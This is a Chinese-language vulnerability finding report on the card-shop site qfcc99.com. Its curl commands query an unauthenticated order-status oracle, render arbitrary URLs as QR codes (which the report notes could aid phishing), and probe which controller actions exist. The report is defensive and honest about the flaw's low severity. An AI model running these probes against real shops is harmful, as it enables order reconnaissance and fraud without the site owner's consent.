# 秋风发卡 qfcc99.com /payApi/common/checkOrderStatus 零鉴权订单支付状态 oracle

## 0. 一句话结论

`POST /payApi/common/checkOrderStatus.html` 零账号、零会话、零 Referer，仅凭 `trade_no` 即可跨会话判定**任意订单**的支付状态并回吐交付页路径，三态响应字节可分（已付 200/93B `code:1` / 未付 200/56B `code:0 not pay` / 不存在 500/6826B ThinkPHP 异常页）。同控制器 `generateQrcode` 亦零鉴权，可将任意 URL 渲染为二维码。它是绕过 `/shopApi/Order/info`「联系方式」前门的**第三条**订单读取通道（前两条：`/payApi/Pay/query`、`/shopApi/Order/list` 精确 contact）。

## 1. 适用面 / 前置条件

- 目标为秋风发卡形态（ThinkPHP 8 发卡商城：`/payApi/*`、`/shopApi/*`、`/merchantApi/*`、`/adminApi/*`）。
- 零账号、零 Cookie、零 token、零 Referer。
- 需要一个存在的 `trade_no`：格式 `JR` + 6 位日期（YYMMDD）+ 6 位 base36（例 `JR2611118KE5F2`）。**含随机段，不可枚举**——单号来源是本条的利用门槛（下单响应 / 收银台 URL / 订单通知邮件 / 客服面），不要盲爆。
- **必须直连**：`curl -k -4 --noproxy '*'`（该域经平台 mitm 代理 TLS 不可用，走代理 = 全阴性假结论）；串行 ≥1.2s，无并发。
- 端点契约可从目标自有收银台页面源码直接确认（非猜测）：页面内有 `$.ajax({url:"/payApi/common/checkOrderStatus.html", type:'post', data:{trade_no:...}})` 与 `<img src="/payApi/common/generateQrcode.html?str=...">`。

## 2. 复现步骤

### 2.1 主判据：三态订单 oracle（零凭据）

```bash
H=https://<target>

# ① 已付单（本次 6 个自建已付单 6/6 命中）
curl -sS -k -4 --noproxy '*' -X POST "$H/payApi/common/checkOrderStatus.html" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'trade_no=JR2611118KE5F2'
# → 200 / 93B
# {"code":1,"msg":"success","time":1794393633,"data":{"url":"/order/result/JR2611118KE5F2"}}

# ② 未付单
curl -sS -k -4 --noproxy '*' -X POST "$H/payApi/common/checkOrderStatus.html" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'trade_no=JR2611115YP3DV'
# → 200 / 56B
# {"code":0,"msg":"not pay","time":1794393654,"data":null}

# ③ 不存在的单号（或缺 trade_no 参数）→ 框架异常页
curl -sS -k -4 --noproxy '*' -X POST "$H/payApi/common/checkOrderStatus.html" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'trade_no=JR261111ZZZZZZ'
# → 500 / 6826B
# <title>系统发生错误</title> ... <h1>Attempt to read property "BFPFC$" on bool</h1> ... ThinkPHP V8.0.3
```

（示例单号均为自建测试单，复用时换成目标环境现取的单号。）

### 2.2 双通道等价（备用入口）

```bash
curl -sS -k -4 --noproxy '*' -X POST "$H/?s=payApi/common/checkOrderStatus" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data 'trade_no=<TRADE_NO>'
# → 与 .html 通道同回显（200/93B）
```

注意：`?s=` 通道**方法敏感**——GET 带 query 会落 500 异常页；`GET/POST /payApi/common/checkOrderStatus.html` 均正常。判活以 `.html` 通道为准。

### 2.3 同控制器第二个零鉴权动作：generateQrcode（任意 URL → 二维码）

```bash
curl -sS -k -4 --noproxy '*' \
  "$H/payApi/common/generateQrcode.html?str=https%253A%252F%252F<target>%252Forder%252Fresult%252FJR2611118KE5F2"
# → 200 / 1107B / content-type text/html，实体为真 PNG
#   file: PNG image data, 200 x 200, 8-bit/color RGB（魔数 89504e47）
```

可用于伪造收银台 / 钓鱼落地（渲染任意 URL），但不回吐任何数据。

### 2.4 动作白名单判据（证明「接口存在」而非前缀兜底）

```bash
for a in index config zzrandact79724; do
  curl -sS -k -4 --noproxy '*' -o /dev/null -w "$a %{http_code} %{size_download}\n" \
    -X POST "$H/?s=payApi/common/$a" \
    -H 'Content-Type: application/x-www-form-urlencoded' --data 'x=1'
done
# → 3/3 404 / 2308B / md5 6746386d5dbe76613c7f484954488d49
#   与随机控制器基线 /?s=payApi/zznotctrl79724/zznotact 逐字节同构
```

⇒ `common` 控制器真实存在，动作逐个白名单注册：`checkOrderStatus`、`generateQrcode` 在册，`index`/`config` 不在。

## 3. 判据

命中需同时满足：

1. 无 Cookie/token 直连 `.html` 通道，已付单 → 200/93B `code:1` + `data.url`；
2. 同一通道未付单 → 200/56B `code:0 "not pay"`；
3. 不存在单号 → 500/6826B ThinkPHP 异常页；
4. 三态字节长两两不同（93B / 56B / 6826B），构成可靠的「订单存在性 + 支付状态」oracle。

## 4. 危害边界（如实，防夸大）

- 与同站另一已知零鉴权通道 `/payApi/Pay/query`（只回 `{"data":{"status":N}}`）相比，本接口**额外回吐 `data.url`**；但 `data.url` 是**静态字符串拼接** `/order/result/<trade_no>`——不含 token/签名/随机段，前端自算即可。
- **拿 url ≠ 读到交付内容**：实测全新会话 `GET /order/result/<trade_no>` → 200/1689B，仅下发新 PHPSESSID 与 Vue3 SPA 壳；真实取数走 `POST /shopApi/Order/info`（带 `trade_no`/`query_password`/`export:1`），而该接口仍被「请使用联系方式重新查询后操作」（91B）拦死。**本缺陷不可升级为读取兑换凭证。**
- 不回吐 cards / buyer_value / 兑换凭证明文；订单号含随机段不可枚举。
- 定位：订单支付状态 + 存在性读取面；为售后社工、订单状态欺诈与订单面侦察降低门槛（绕过联系方式前门）。
- 定级 low（同族第 3 副本，不重复计 high）。

## 5. 证伪条件（任一触发即不成立）

1. 同一 trade_no 不带任何 Cookie/token 返回 401/403（如「请先登录！」）→ 零鉴权不成立；
2. 已付与未付响应字节长相同 → 三态 oracle 不成立；
3. `/order/result/<trade_no>` 或 `Order/info` 能凭该 url 直接读出交付内容 → 危害应上修至 high；
4. `common/index`、`common/config` 也回业务 JSON → 动作白名单判据不成立（控制器是前缀兜底）。

## 6. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| curl 返回 000 / TLS EOF | 走了 mitm/平台代理；加 `--noproxy '*'`（或 requests `trust_env=False`） |
| `?s=` 通道 500 异常页 | 用了 GET；改用 POST + body，或走 `.html` 通道 |
| 500 但页脚无版本行 | 生产模式/自定义异常页；三态 oracle 仍可用（用状态码 + 字节长判） |
| 已付单却回 `code:0` | 单号未支付或属其它站点实例；先用已知已付单做正控 |
| 拿不到 trade_no | 本条为读取侧 oracle；单号需从下单响应/收银台 URL/邮件获取，不要爆破 |

## 7. 复现纪律

全程只读：不建单、不支付、不核销、不改任何状态；不复用真实买家单号；零口令/凭据投放；串行 ≥1.2s、无并发无字典无重试无 DoS。

## 8. 来源

- 验证记录：task#200 / finding_id=1916（verdict=verified、status=confirmed），2026-11-11 10:38~10:44 UTC，执行机 curl 8.x `-k -4 --noproxy '*'` 直连 https://qfcc99.com，共 11 发。
- 契约出处：目标自有收银台页页内 `$.ajax({url:"/payApi/common/checkOrderStatus.html",...})` 与 `<img src="/payApi/common/generateQrcode.html?str=...">`（前端原文，非猜测）。